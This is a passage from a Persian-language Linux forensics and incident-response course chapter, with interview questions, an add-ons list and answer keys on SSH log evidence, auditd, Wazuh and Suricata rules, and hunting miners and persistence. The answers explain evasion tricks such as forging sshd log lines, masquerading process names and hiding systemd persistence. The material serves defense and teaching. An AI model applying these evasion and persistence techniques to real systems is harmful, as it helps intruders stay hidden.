تیم IT می‌گوید کسی این کار را نکرده.
با ruleهای auditd این فصل، کدام سؤال‌ها را می‌توانید جواب دهید و کدام را نه؟
قدم‌های investigation و containment را به ترتیب بنویسید.

## 9. سؤال‌های مصاحبه

جواب‌ها در «کلید جواب مصاحبه» در انتهای فصل هستند.

1. ‏**[L1]** روی یک سرور Ubuntu و یک سرور RHEL، شواهد login با SSH را اول کجا نگاه می‌کنید؟
2. ‏**[L1]** تفاوت journald و rsyslog چیست؟ چرا ممکن است روی یک Debian جدید auth.log نباشد؟
3. ‏**[L1]** اسم یک process شبیه kernel thread است. چطور می‌فهمید واقعی است؟
4. ‏**[L2]** قدم‌به‌قدم توضیح دهید یک سرور Linux با CPU بالا را چطور investigate می‌کنید.
5. ‏**[L2]** ‏auid چیست و در investigation چه کمکی می‌کند؟ کجا کمکی نمی‌کند؟
6. ‏**[L2]** جاهای رایج persistence در Linux را به ترتیبی که چک می‌کنید بگویید.
7. ‏**[L2]** ‏config مربوط به auditd ما برای کم کردن نویز فقط `auid>=1000` را ثبت می‌کند. ایدهٔ خوبی است؟
8. ‏**[L2]** یک miner پیدا کرده‌اید. الان kill می‌کنید؟
9. ‏**[L2]** چطور مطمئن می‌شوید یک خط در auth.log واقعی است؟
10. ‏**[L3]** برای 300 سرور Linux و SIEM که بر اساس حجم لایسنس می‌شود، ruleهای auditd را چطور طراحی می‌کنید؟
11. ‏**[L3]** مهاجم root داشته و client می‌خواهد سرور را پاک کند، نه rebuild. چه می‌گویید؟
12. ‏**[L3]** ‏detection شما برای «brute force و بعد login موفق» یک مورد واقعی را از دست داد. دلیل‌های احتمالی چیست و چطور درستش می‌کنید؟
13. ‏**[L2، تجربه]** از lab خودتان یک مورد بگویید که telemetry شما را گمراه کرد یا یک detection کار نکرد.

## 10. افزوده‌ها

این بخش ایده‌هایی است که هنگام نوشتن فصل به ذهن رسید و همه پیاده شده‌اند.

- ‏**افزوده 1، اسکریپت triage مربوط به process** : `BASE-02/BASE-02-proc-triage.sh` همهٔ processها را برای پنج نشانه scan می‌کند: kernel thread جعلی، exe پاک‌شده، اجرا از مسیر writable یا مخفی، LD_PRELOAD و CPU بالا.
  با `-p` گزارش کامل یک PID و با `--collect` کپی evidence همراه manifest از SHA-256 را می‌دهد.
- ‏**افزوده 2، اسکریپت hunt مربوط به persistence** : `BASE-02/BASE-02-hunt-persistence.sh` حدود 15 جای persistence را روی Debian و RHEL چک می‌کند و برای هر فایل می‌پرسد package صاحبش است یا نه.
  خروجی HIGH، MED و INFO دارد. روی سرور تمیز Ubuntu 24.04 هیچ HIGH نداد و روی شبیه‌سازی همهٔ persistenceها را HIGH گزارش کرد.
- ‏**افزوده 3، proc-triage داخل Wazuh** : در `BASE-02/BASE-02-wazuh-agent-linux.xml` اسکریپت triage هر 300 ثانیه با command monitoring اجرا می‌شود و ruleهای 100230 تا 100234 خروجی آن را alert می‌کنند.
  یعنی نشانه‌های /proc بدون EDR به SIEM می‌رسند.
  این کار `logcollector.remote_commands=1` را روی agent لازم دارد، چون command از agent.conf مرکزی می‌آید.
- ‏**افزوده 4، ruleهای Suricata برای Stratum** : `BASE-02/BASE-02-suricata.rules` سه rule برای login مربوط به JSON-RPC و پیام‌های mining.subscribe و mining.authorize دارد.
  با Suricata 7.0.3 روی یک PCAP از همین شبیه‌سازی تست شد و هر سه alert دادند.
  برای استفاده در Security Onion 2.4 آن را به‌عنوان rule محلی اضافه کنید. مسیر دقیق منو بین نسخه‌های 2.4 فرق دارد، پس از مستندات نسخهٔ خودتان پیروی کنید.
  محدودیت: poolهای TLS را نمی‌بیند.
- ‏**افزوده 5، rule مربوط به correlation با پنجرهٔ یک‌ساعته** : rule 100220 همان منطق 40112 را با پنجرهٔ 3600 ثانیه دارد (بخش 6.7).
- ‏**افزوده 6، تست جعل لاگ** : در بخش 3.5 با `logger` یک خط sshd جعلی ساخته شد و با فیلدهای trusted در journal از خط واقعی جدا شد.
  این تست را یک بار در lab خودتان انجام دهید تا در حادثهٔ واقعی به متن syslog اعتماد کورکورانه نکنید.
- ‏**افزوده 7، ترتیب ruleهای auditd** : در `BASE-02/BASE-02-audit.rules` watch ابزارها بالای rule کلی execve است و فایل با `-c` load می‌شود.
  هر دو رفتار (اولین match برنده و توقف load روی parent ناموجود) در محیط تست دیده و اصلاح شد.
- ‏**افزوده 8، شبیه‌سازی امن miner** : `BASE-02/BASE-02-simulate-miner.sh` بدون هیچ کد mining، همان آثار miner واقعی را می‌سازد، زمان انقضا دارد، فقط به IP خصوصی وصل می‌شود، روی hostname غیر از srv-lnx01 اجرا نمی‌شود و `--cleanup` و `--status` دارد.
- ‏**افزوده 9، FIM برای کلیدهای همهٔ کاربرها** : در agent.conf پوشه‌های `/home/*/.ssh` و user unitها با wildcard و realtime مانیتور می‌شوند و ruleهای 100240 و 100241 آن‌ها را alert می‌کنند.
  ‏auditd این فصل فقط `/root/.ssh` را watch می‌کند. FIM شکاف home کاربرها را پر می‌کند (سؤال 20 آزمون).
- ‏**افزوده 10، ruleهای Sigma** : `BASE-02/BASE-02-sigma-rules.yml` هشت rule دارد و همه با `sigma convert -t lucene` بدون خطا تبدیل شدند.
  ‏tagها با tacticهای جدید v19 به بعد نوشته شده‌اند (stealth، defense-impairment).
- ‏**افزوده 11، تغییرات نسخه‌ها در یک جا** : Debian 12 بدون rsyslog، Debian 13 بدون last و lastb، OpenSSH 9.8 با sshd-session، Wazuh 4.9 با journald پیش‌فرض، Ubuntu 26.04 با sudo-rs، و ATT&CK v19 با T1685 به‌جای T1562.
  همه در متن، در همان جایی که اثر دارند، آمده‌اند.
- ‏**افزوده 12، برای فردا بخوانید** : این منابع انگلیسی را بخوانید:
  - ‏man page مربوط به `auditctl(8)` و `audit.rules(7)`، بخش‌های `-w`، `-a` و `-F`.
  - ‏man page مربوط به `proc(5)`، فقط بخش‌های `/proc/pid/exe`، `cmdline`، `comm`، `stat` و `cgroup`.
  - ‏man page مربوط به `systemd.unit(5)`، بخش «Unit File Load Path».
  - ‏man page مربوط به `sshd_config(5)`، توضیح Include و AuthorizedKeysFile.
  - ‏Wazuh : فایل `ruleset/rules/0095-sshd_rules.xml` و rule 40112 در `0280-attack_rules.xml` روی manager خودتان.
  - ‏MITRE ATT&CK : صفحهٔ T1496.001 و T1543.002 و بخش Detection آن‌ها.
  - ‏Red Hat : فصل «Auditing the system» در راهنمای Security Hardening برای RHEL 9.

## کلید جواب آزمون

**جواب 1** : ب) `/var/log/secure`.
در RHEL، rsyslog خط `authpriv.* /var/log/secure` را دارد.
‏`/var/log/messages` همه چیز را جز authpriv و mail و cron دارد.
همین لاگ‌ها در journal هم هستند: `journalctl -u sshd`.

**جواب 2** : ج) `/proc/PID/exe`.
‏exe یک symlink است که kernel می‌سازد و به فایل واقعی اشاره می‌کند، حتی اگر پاک شده باشد (با پسوند ` (deleted)`).
‏cmdline را خود برنامه تعیین می‌کند و با `exec -a` یا نوشتن روی argv عوض می‌شود.
‏comm و خط Name در status اسم فایل را دارند، ولی برنامه می‌تواند با `prctl(PR_SET_NAME)` آن را هم عوض کند.

**جواب 3** :
‏auid (audit user ID یا loginuid) شناسهٔ کاربری است که در لحظهٔ login ثبت می‌شود.
‏pam_loginuid آن را هنگام login تنظیم می‌کند و در `/proc/PID/loginuid` نگه داشته می‌شود.
بعد از آن با sudo، su یا setuid عوض نمی‌شود، چون kernel اجازهٔ تغییرش را به process معمولی نمی‌دهد.
برای همین در event بعد از `sudo -i`، uid برابر root است ولی auid همان کاربر اصلی است.

**جواب 4** :
‏unit مربوط به auditd در RHEL گزینهٔ `RefuseManualStop=yes` دارد.
‏systemctl اجازهٔ stop دستی و در نتیجه restart را نمی‌دهد، تا ثبت شود که چه کسی audit را متوقف کرده.
دستور درست: `service auditd restart`.
این دستور از اسکریپت قدیمی استفاده می‌کند و auditd را با سیگنال درست restart می‌کند تا auid کسی که آن را عوض کرد ثبت شود.
برای فقط بارگذاری دوبارهٔ ruleها `augenrules --load` کافی است.

**جواب 5** : خط PID 5120 مشکوک است.
- ‏PPID برابر 1 است، نه 2. kernel threadها فرزند kthreadd (PID 2) هستند.
- ‏VSZ و RSS دارد. kernel thread حافظهٔ user-space ندارد.
- ‏user برابر www-data است. kernel threadها همیشه root هستند.
- ‏STAT برابر R با این مشخصات یعنی یک process user-space که CPU می‌سوزاند.
قدم بعد: `ls -l /proc/5120/exe` و `cat /proc/5120/cgroup`.
احتمالاً از طریق وب‌سرور (کاربر www-data) آمده. سراغ لاگ وب‌سرور و پوشه‌های قابل نوشتن آن بروید.

**جواب 6** :
در RHEL، journald با `Storage=auto` کار می‌کند و پوشهٔ `/var/log/journal` به‌طور پیش‌فرض ساخته نمی‌شود.
پس journal در `/run/log/journal` (RAM) است و با reboot پاک می‌شود.
‏rsyslog هنوز فایل‌های `/var/log/secure` و `/var/log/messages` را دارد.

```bash
# RHEL 9 server, root shell
mkdir -p /var/log/journal
systemd-tmpfiles --create --prefix /var/log/journal
systemctl restart systemd-journald
journalctl --disk-usage
```

یا در یک drop-in `Storage=persistent` بگذارید (`/etc/systemd/journald.conf.d/50-persistent.conf` با بخش `[Journal]`).
از boot بعد، `journalctl --list-boots` بیشتر از یک خط نشان می‌دهد.

**جواب 7** :

```text
-w /etc/ld.so.preload -p wa -k preload_watch
```

در یک فایل مثل `/etc/audit/rules.d/60-preload.rules`.
بارگذاری با `augenrules --load` و تأیید با `auditctl -l | grep preload_watch`.
‏watch حتی اگر فایل هنوز وجود نداشته باشد کار می‌کند، به شرط اینکه پوشهٔ `/etc` وجود داشته باشد.
تست مثبت (فقط در lab): `touch /etc/ld.so.preload && rm /etc/ld.so.preload`، بعد `ausearch -k preload_watch -i`.

**جواب 8** :

```text
-a always,exit -F arch=b64 -S execve,execveat -F key=exec_all
-a always,exit -F arch=b32 -S execve,execveat -F key=exec_all
```

خط b32 لازم است، چون برنامهٔ 32 بیتی روی kernel 64 بیتی syscallهای 32 بیتی را با شماره‌های دیگری صدا می‌زند.
بدون آن، یک binary 32 بیتی از چشم auditd پنهان می‌ماند.

**جواب 9** :
‏brute force روی deploy از 10.10.99.5 به رمز درست رسید.
‏session در همان ثانیه بسته شد، یعنی ابزار فقط رمز را تست کرد.
‏PIDهای متفاوت sshd یعنی اتصال‌های موازی.
‏Wazuh روی خط Accepted اول 5715 را می‌زند، و چون همان IP در 240 ثانیهٔ قبل alert گروه authentication_failures داشته (5763)، rule 40112 با level 12 alert می‌شود.
خط‌های session opened و closed جدا decode می‌شوند و alert مهمی نمی‌سازند.

**جواب 10** :

```bash
# SRV-LNX01, root shell (RHEL: -u sshd)
journalctl -u ssh --since "24 hours ago" --no-pager \
  | grep -oE 'Failed password for (invalid user )?[^ ]+ from [0-9a-fA-F:.]+' \
  | awk '{print $NF}' | sort | uniq -c | sort -rn | head -n 20
```

- ‏**-u ssh** : فقط unit مربوط به SSH. پیام‌های sshd-session در OpenSSH 9.8 به بعد هم داخل همین unit هستند.
- ‏**grep -oE** : فقط بخش مربوط به failure، با کاربر ناموجود یا موجود.
- ‏**awk '{print $NF}'** : آخرین کلمه، یعنی IP.
- ‏**uniq -c و sort -rn** : شمارش و مرتب‌سازی نزولی.
روی سرور با rsyslog همین pipeline را روی `/var/log/auth.log` هم می‌شود زد.

**جواب 11** : ج) `/var/spool/cron/crontabs/deploy`.
گزینهٔ ب مسیر RHEL (cronie) است.
گزینهٔ الف یک فایل system crontab است که ستون user دارد، نه crontab کاربر.

**جواب 12** : هر سه از این‌ها قابل قبول است:
- ‏**generator** : فایل اجرایی در `/etc/systemd/system-generators/` یا `/usr/lib/systemd/system-generators/` که در هر boot و daemon-reload اجرا می‌شود و unit را در `/run/systemd/generator*` می‌سازد.
- ‏**drop-in روی یک unit سالم** : `/etc/systemd/system/ssh.service.d/override.conf` با `ExecStartPre=` یا `ExecStartPost=`.
  ‏unit اصلی سالم است و `systemctl cat` تنها جایی است که drop-in را کنارش نشان می‌دهد.
- ‏**user unit با linger** : unit در `~/.config/systemd/user/` و فایل کاربر در `/var/lib/systemd/linger/`.
  در `systemctl list-unit-files` سیستم دیده نمی‌شود.
- ‏**unit در `/usr/lib/systemd/system/`** : جای unitهای package. کسی آنجا دنبال unit دست‌ساز نمی‌گردد. `dpkg -S` یا `rpm -qf` آن را لو می‌دهد.
- ‏**rc.local** : اگر `/etc/rc.local` اجرایی باشد، generator مربوط به systemd آن را به‌صورت `rc-local.service` اجرا می‌کند.

**جواب 13** :
- ‏**چه کسی** : ‏auid=deploy. کاربری که login کرده deploy است.
- ‏**با چه دسترسی** : uid و euid برابر root، یعنی با sudo. egid برابر crontab است چون `/usr/bin/crontab` در Debian و Ubuntu setgid گروه crontab است.
- ‏**چه کاری** : ‏syscall برابر rename با key مربوط به cron. یعنی crontab فایل موقت را جای crontab یک کاربر گذاشت. این شکل همیشگی `crontab -` یا `crontab -e` است.
  از روی uid و ses می‌شود گفت crontab مربوط به root بوده، چون بدون `-u` crontab کاربر فعلی (root) را عوض می‌کند. برای تأیید، recordهای PATH همین event را ببینید.
- ‏**نوع session** : ‏tty=(none) و ses=14، یعنی یک session غیرتعاملی، مثل `ssh host 'command'`.
- ‏**ppid=4203** : همان `bash -s` که با sudo اجرا شده.

**جواب 14** :

```xml
<group name="local,base02,sshd,">
  <rule id="100223" level="10">
    <if_sid>5715</if_sid>
    <match>Accepted publickey for root from</match>
    <description>BASE-02: root logged in over SSH with a key from $(srcip)</description>
    <mitre>
      <id>T1021.004</id>
      <id>T1098.004</id>
    </mitre>
    <group>base02_ssh,</group>
  </rule>
</group>
```

- ‏**if_sid 5715** : فقط روی loginهای موفق ارزیابی می‌شود.
- ‏**match** : متن ساده. خود خط sshd در OpenSSH بعد از این متن نوع و fingerprint کلید را هم دارد.
- تست در wazuh-logtest با خط `Dec 10 03:25:11 srv-lnx01 sshd[4410]: Accepted publickey for root from 10.10.99.5 port 52901 ssh2: ED25519 SHA256:wqGXQa7AfgON4wCFLJ1+Bbzsz2ZioHYoTjMOYawP4E4`.
‏rule 100222 در فایل فصل همهٔ روش‌های login مربوط به root را می‌گیرد. این rule فقط کلید را جدا می‌کند تا level متفاوت داشته باشد.
اگر هر دو در یک فایل باشند، ترتیب و level را با logtest چک کنید.

**جواب 15** :
برای syscall ruleها، auditd اولین rule که match کند را استفاده می‌کند و key همان rule ثبت می‌شود.
‏watch با `-p x` هم در عمل یک rule روی exec است.
چون rule کلی execve بالاتر است، اجرای chattr با key کلی ثبت می‌شود و rule مربوط به chattr_use هیچ‌وقت match نمی‌کند.
درمان: watch مربوط به chattr را بالای rule کلی بگذارید، `augenrules --load`، بعد تست مثبت:
`chattr +i /tmp/t; chattr -i /tmp/t; ausearch -k chattr_use -i`.
اثبات یعنی دیدن event با key جدید، نه دیدن rule در `auditctl -l`.

**جواب 16** :
موافق نیستم، دست‌کم نه برای rule مربوط به اجرا از مسیرهای مشکوک.
در سناریوی این فصل miner را systemd اجرا کرد و auid آن unset بود.
با این فیلتر، exec مربوط به `/dev/shm/kswapd0` ثبت نمی‌شد و rule 100204 کور می‌شد.
هر persistence که با systemd یا یک daemon اجرا شود auid ندارد.
‏cron هم در Ubuntu auid برابر root (صفر) می‌گیرد و با `auid>=1000` حذف می‌شود.
راه بهتر: exclude مسیرهای مشخص و پرنویز (مثلاً اسکریپت monitoring شناخته‌شده با `-F exe=`) و نگه داشتن rule اجرا از /tmp، /var/tmp و /dev/shm بدون فیلتر auid.

**جواب 17** :
‏40112 فقط login خود hydra در 03:12:31 را گرفت، چون 2 ثانیه بعد از 5763 بود.
‏login واقعی مهاجم در 03:18:40، یعنی بیش از 240 ثانیه بعد از آخرین alert مربوط به failure بود و 40112 آن را نگرفت.
پیشنهاد: rule مثل 100220 با `timeframe="3600"` و `same_source_ip`.
هزینه: manager باید state یک ساعت را نگه دارد. adminی که چند بار رمز را اشتباه زده و بعد درست وارد شده هم alert می‌سازد.
این false positive را با پایین آوردن level برای IPهای segment مربوط به admin کنترل کنید، نه با حذف rule.

**جواب 18** :
‏`last` از wtmp می‌خواند و OpenSSH فقط برای sessionهایی که pty گرفته‌اند در wtmp می‌نویسد.
‏loginهای hydra و `ssh host 'command'` بدون pty هستند.
پس این sessionها فقط در auth.log یا journal، در logind و در auditd (USER_LOGIN و USER_START) هستند.

**جواب 19** :
به احتمال زیاد benign true positive است. rule درست کار کرده، ولی فعالیت مخرب نیست.
وقتی package یک binary را جایگزین می‌کند، processهایی که با نسخهٔ قدیمی شروع شده‌اند `(deleted)` نشان می‌دهند.
ترتیب چک:
1. ‏`ls -l /proc/812/exe` و `ps -o lstart= -p 812` : مسیر package (`/usr/sbin/sshd`) و زمان شروع قبل از 02:00.
2. ‏`dnf history list openssh-server` و `/var/log/dnf.rpm.log` : به‌روزرسانی در 02:00 و نسخه‌ها.
3. ‏`rpm -V openssh-server` : فایل جدید روی دیسک دست نخورده است.
4. ‏`tr '\0' ' ' < /proc/812/cmdline` و `cat /proc/812/cgroup` : cmdline عادی و cgroup برابر sshd.service یا یک session مربوط به SSH.
5. ‏`ss -tnp | grep 'pid=812,'` : فقط پورت 22 یا اتصال‌های SSH عادی.
اگر همه درست بود: verdict برابر benign true positive.
اقدام: ‏`needs-restarting -s` (از dnf-utils) فهرست سرویس‌هایی که باید restart شوند را می‌دهد. sshd را restart کنید یا زمان‌بندی کنید، چون تا restart نشود patch امنیتی عملاً اعمال نشده.
‏tune: alert مربوط به DELETED_EXE برای مسیرهای مال package را در پنجرهٔ بعد از update پایین‌تر بیاورید، نه اینکه کاملاً حذف کنید.
اگر یکی از چک‌ها نخواند (مثلاً زمان شروع بعد از update، یا مسیر غیر package)، verdict عوض می‌شود و escalate می‌کنید.

**جواب 20** :
چیزهایی که می‌توانید جواب دهید:
- ‏**چه چیزی تغییر کرد** : FIM با report_changes diff و کلید جدید را دارد. fingerprint را با `ssh-keygen -lf` بگیرید.
- ‏**آیا کلید استفاده شده** : sshd برای login با کلید fingerprint را در خط Accepted می‌نویسد: `grep -F 'SHA256:...' /var/log/auth.log` یا journal.
- ‏**چه کسی آن موقع login بود** : Accepted و logind در بازهٔ 02:10 تا 02:15.
- ‏**چه processهایی اجرا شدند** : `ausearch -ts 12/10/26 02:13:00 -te 12/10/26 02:15:00 -k base02_exec -i` و ses هر کدام.
چیزهایی که نمی‌توانید با اطمینان جواب دهید:
- ‏**چه process دقیقاً فایل را نوشت** : ruleهای auditd این فصل فقط `/root/.ssh` را watch می‌کنند. FIM بدون whodata کاربر را نمی‌گوید.
  اگر مهاجم با `echo ... >> authorized_keys` نوشته باشد، این یک builtin در bash است و هیچ execی ثبت نمی‌شود.
قدم‌ها به ترتیب:
1. کپی فایل و diff از FIM را در evidence نگه دارید.
2. بپرسید آیا build01 وجود دارد و آیا change ticket برای کلید CI هست. اگر بله، benign است و فرایند ثبت تغییر را اصلاح کنید.
3. اگر نه: loginها و sessionهای اطراف 02:14 و استفادهٔ کلید را پیدا کنید.
4. ‏containment: خط کلید را با بخش base64 آن پاک کنید، `usermod --expiredate 1 deploy` و `loginctl terminate-user deploy`، IP مبدأ را block کنید.
5. ‏hunt: همان fingerprint روی سرورهای دیگر، و اسکریپت hunt روی این سرور.
6. ‏detection: FIM را با whodata برای `/home/*/.ssh` روشن کنید، یا برای کاربرهای مهم watch جدا در auditd بنویسید. `-w` در auditd wildcard قبول نمی‌کند.

## کلید جواب مصاحبه

### پرسش 1 : شواهد login با SSH

**جواب نمونه** :
- روی هر دو اول journal: `journalctl -u ssh` در Ubuntu و `journalctl -u sshd` در RHEL، با `-o short-iso`.
- فایل متنی: `/var/log/auth.log` در Ubuntu و `/var/log/secure` در RHEL، اگر rsyslog نصب است.
- خط‌های کلیدی: Accepted، Failed password، Invalid user، و `New session` در logind.
- ‏auditd اگر فعال است: USER_LOGIN با `ausearch -m USER_LOGIN -i`.
- ‏`last` را آخر نگاه می‌کنم و می‌دانم sessionهای بدون pty را ندارد.

**آنچه مصاحبه‌گر می‌سنجد** : اینکه تفاوت توزیع‌ها را می‌دانید و به یک منبع بسنده نمی‌کنید.

**جواب ضعیف** : «auth.log را grep می‌کنم.» روی RHEL و Debian 12 آن فایل وجود ندارد.

**سؤال پیگیری** : «اگر journal فقط از آخرین boot را داشت؟»
جواب کوتاه : لاگ‌های قبلی را از SIEM می‌گیرم، و journal را persistent می‌کنم. نبودن لاگ قبل از boot را در گزارش به‌عنوان شکاف می‌نویسم.

### پرسش 2 : journald و rsyslog

**جواب نمونه** :
- ‏journald لاگ همهٔ unitها، kernel و syslog را به‌صورت ساختاریافته و با فیلدهای trusted ذخیره می‌کند.
- ‏rsyslog پیام‌ها را (معمولاً از journal) می‌گیرد، بر اساس facility و severity در فایل‌های متنی می‌نویسد یا به سرور دیگر می‌فرستد.
- از Debian 12 به بعد rsyslog به‌طور پیش‌فرض نصب نیست. پس auth.log هم نیست و journal منبع اصلی است.
- ‏journald فیلدهایی مثل `_PID`، `_COMM` و `_SYSTEMD_UNIT` را خودش پر می‌کند و برنامه نمی‌تواند جعلشان کند.

**آنچه مصاحبه‌گر می‌سنجد** : شناخت جریان لاگ در Linux امروزی، نه فقط Linux ده سال پیش.

**جواب ضعیف** : «هر دو یکی‌اند.» این جواب تفاوت فیلدهای trusted را که برای اثبات جعل لاگ لازم است نمی‌بیند.

**سؤال پیگیری** : «SIEM شما از کدام می‌خواند؟»
جواب کوتاه : ‏Wazuh از 4.9 به بعد به‌طور پیش‌فرض journald را می‌خواند. اگر فایل را هم اضافه کنم، eventها دو بار می‌آیند.

### پرسش 3 : ‏kernel thread واقعی یا جعلی

**جواب نمونه** :
- ‏PPID واقعی 2 (kthreadd) است.
- ‏`/proc/PID/exe` ندارد و readlink خطا می‌دهد.
- ‏cmdline خالی است، VSZ و RSS صفر است.
- ‏flag مربوط به PF_KTHREAD در فیلد نهم `/proc/PID/stat` روشن است.
- هیچ‌کدام از این‌ها را برنامهٔ user-space نمی‌تواند جعل کند.

**آنچه مصاحبه‌گر می‌سنجد** : اینکه به اسم اعتماد نمی‌کنید و ویژگی‌های kernel را می‌شناسید.

**جواب ضعیف** : «اسمش داخل کروشه است، پس kernel thread است.» کروشه را هر کسی با `exec -a` می‌گذارد.

**سؤال پیگیری** : «اگر اسم process دقیقاً اسم یک kernel thread واقعی مثل kswapd0 باشد؟»
جواب کوتاه : ‏`pgrep kswapd0` دو نتیجه می‌دهد. با PPID و exe آن‌ها را جدا می‌کنم.

### پرسش 4 : ‏investigation سرور با CPU بالا

**جواب نمونه** :
- ‏`top` برای مصرف لحظه‌ای، `ps` برای PPID، زمان شروع، comm و args.
- ‏/proc: exe، cmdline، cgroup، loginuid، fd و ss.
- ‏evidence قبل از هر اقدام: کپی exe از /proc، environ، maps، hash.
- از cgroup به unit یا session می‌رسم. بعد همهٔ persistence: unitها، cron، کلیدهای SSH، chattr.
- با auditd و auid و ses می‌فهمم چه کسی unit را ساخت. با auth.log و journal می‌فهمم آن کاربر چطور login کرد.
- ‏containment به ترتیب: دسترسی، persistence، process، ریشه، scope.

**آنچه مصاحبه‌گر می‌سنجد** : روش، ترتیب و اینکه قبل از kill کردن فکر می‌کنید.

**جواب ضعیف** : «process را kill می‌کنم و CPU را چک می‌کنم.» miner با watchdog یا cron برمی‌گردد و evidence رفته.

**سؤال پیگیری** : «اگر CPU بالا مال یک process قانونی مثل java باشد؟»
جواب کوتاه : باز هم exe و cgroup و fd را چک می‌کنم. یک miner می‌تواند داخل یک JVM یا از طریق یک آسیب‌پذیری وب اجرا شود. به رفتار و اتصال‌ها نگاه می‌کنم، نه به اسم.

### پرسش 5 : ‏auid

**جواب نمونه** :
- ‏auid کاربری است که در ابتدا login کرده و با sudo و su عوض نمی‌شود.
- کمک می‌کند: کار root را به کاربر واقعی پشتش وصل می‌کند. با ses همهٔ کارهای یک login را پیدا می‌کنم.
- کمک نمی‌کند: processهایی که systemd یا daemonها اجرا می‌کنند auid ندارند (unset).
  ‏cron در Ubuntu یک auid تازه (معمولاً root) می‌گیرد.
- پس برای miner که از unit اجرا شده، باید سراغ eventی بروم که unit را ساخت.

**آنچه مصاحبه‌گر می‌سنجد** : شناخت عمیق‌تر از «auid یعنی کاربر واقعی».

**جواب ضعیف** : «auid همیشه کاربر واقعی را نشان می‌دهد.» برای persistence که بدون login اجرا می‌شود غلط است.

**سؤال پیگیری** : «آیا root می‌تواند auid را عوض کند؟»
جواب کوتاه : process با CAP_AUDIT_CONTROL می‌تواند loginuid را تنظیم کند. اگر `loginuid_immutable` با `--loginuid-immutable` در auditctl تنظیم شده باشد، بعد از تنظیم اول قابل تغییر نیست. این را روی هر توزیع تست کنید.

### پرسش 6 : ترتیب hunt مربوط به persistence

**جواب نمونه** :
- ‏systemd: unitهای `/etc/systemd/system`، unitهای بدون package در `/usr/lib/systemd/system`، drop-inها، timerها، generatorها، user unitها و linger.
- ‏cron و at: `/etc/crontab`، `/etc/cron.d`، پوشه‌های periodic، spool کاربرها، `atq`.
- ‏SSH: authorized_keys همهٔ کاربرها و root، و `sshd -T` برای AuthorizedKeysFile غیر پیش‌فرض.
- حساب‌ها و sudo: UID 0 اضافه، عضو جدید sudo یا wheel، فایل جدید در sudoers.d.
- ‏shell init، `/etc/ld.so.preload`، PAM، rc.local، motd، udev، kernel module.
- و فایل‌های immutable با lsattr، چون مهاجم آن‌ها را برای ماندگاری قفل می‌کند.
- برای هر فایل: ‏package صاحبش هست؟ کی تغییر کرد؟

**آنچه مصاحبه‌گر می‌سنجد** : پوشش کامل و یک روش تکرارپذیر.

**جواب ضعیف** : «crontab -l می‌زنم.» این فقط crontab کاربر فعلی را نشان می‌دهد.

**سؤال پیگیری** : «روی 200 سرور چطور؟»
جواب کوتاه : یک اسکریپت یا ابزار مثل Velociraptor (در فصل‌های بعد) که خروجی یکسان بدهد، و stack counting: چیزی که فقط روی یک سرور هست مشکوک‌تر است.

### پرسش 7 : فیلتر `auid>=1000` (جواب واضح ناقص است)

**جواب نمونه** :
- برای ثبت فعالیت کاربرهای تعاملی خوب است و نویز را کم می‌کند.
- ولی processهای systemd auid ندارند و cron در Ubuntu auid برابر root می‌گیرد.
- ‏miner، backdoor و هر persistence که بدون login اجرا شود با این فیلتر دیده نمی‌شود.
- دو لایه پیشنهاد می‌دهم: rule کاربرها با فیلتر auid، و rule جدا بدون فیلتر برای اجرا از مسیرهای writable و تغییر جاهای persistence.

**آنچه مصاحبه‌گر می‌سنجد** : اینکه یک «best practice» رایج را بدون فکر کپی نمی‌کنید.

**جواب ضعیف** : «بله، نویز را کم می‌کند.» درست است، ولی نقطهٔ کور را نمی‌بیند.

**سؤال پیگیری** : «پس نویز را چطور کم می‌کنی؟»
جواب کوتاه : exclude بر اساس `-F exe=` برای برنامه‌های مشخص و پرتکرار، بعد از اندازه‌گیری با `aureport -x --summary`.

### پرسش 8 : ‏kill کردن miner (جواب واضح غلط است)

**جواب نمونه** :
- نه، اول نه.
- اول evidence: exe از /proc (چون معمولاً روی دیسک پاک شده)، cmdline، environ، اتصال‌ها، cgroup.
- بعد پیدا کردن چیزی که آن را برمی‌گرداند: unit، cron، watchdog.
- بعد قطع دسترسی مهاجم، برداشتن persistence به ترتیب، و stop کردن unit که کل cgroup را می‌کشد.
- استثنا: اگر miner آسیب واقعی می‌زند (مثلاً سرور تولید را از کار انداخته)، با client هماهنگ می‌کنم. ولی حتی آنجا جمع‌آوری evidence چند دقیقه بیشتر طول نمی‌کشد.

**آنچه مصاحبه‌گر می‌سنجد** : تعادل بین سرعت و evidence، و شناخت watchdogها.

**جواب ضعیف** : «فوراً kill -9.» یک دقیقه بعد برمی‌گردد و exe پاک‌شده دیگر قابل بازیابی نیست.

**سؤال پیگیری** : «اگر process دوباره بالا بیاید و PID عوض شود؟»
جواب کوتاه : این نشانهٔ watchdog است. ‏PPID یا cgroup process جدید را نگاه می‌کنم تا به سازنده برسم.

### پرسش 9 : واقعی بودن خط auth.log

**جواب نمونه** :
- هر کاربر محلی با `logger -t sshd` می‌تواند خطی با ظاهر sshd بنویسد.
- در journal با `-o verbose` فیلدهای trusted را نگاه می‌کنم: `_COMM` و `_EXE` باید sshd یا sshd-session باشند و `_SYSTEMD_UNIT` باید ssh.service یا sshd.service باشد.
- در auditd، USER_LOGIN یا USER_AUTH با همان زمان و PID.
- در logind، `New session` با همان زمان.

**آنچه مصاحبه‌گر می‌سنجد** : شک سالم به evidence و دانستن اینکه کدام فیلد قابل جعل است.

**جواب ضعیف** : «خط در auth.log هست، پس اتفاق افتاده.»

**سؤال پیگیری** : «اگر مهاجم root باشد؟»
جواب کوتاه : root می‌تواند journal و audit.log را هم دستکاری کند. برای همین لاگ باید زود به SIEM برود. نسخهٔ SIEM منبع مستقل است.

### پرسش 10 : طراحی auditd برای 300 سرور (L3)

**جواب نمونه** :
- اول اندازه‌گیری: روی چند سرور نماینده یک هفته با ruleهای کامل، و `aureport --summary` و `aureport -x --summary`.
- لایهٔ ثابت و کم‌حجم روی همه: watchهای persistence (systemd، cron، SSH، sudoers، PAM، ld.so.preload)، module load، تغییر config مربوط به audit، اجرا از /tmp، /var/tmp و /dev/shm.
- لایهٔ پرحجم (همهٔ execveها) فقط روی سرورهای حساس، یا با exclude برنامه‌های پرتکرار و شناخته‌شده.
- در SIEM: rule مربوط به execve پایه را level صفر یا پایین می‌گذارم و فقط فرزندهای مشکوک را alert می‌کنم، ولی eventها را برای hunt نگه می‌دارم اگر لایسنس اجازه دهد.
- ‏backlog و `--backlog_wait_time` را تنظیم می‌کنم و `lost` را در auditctl -s مانیتور می‌کنم.
- ‏`-e 2` در production، با فرایند تغییر که reboot را در نظر بگیرد.
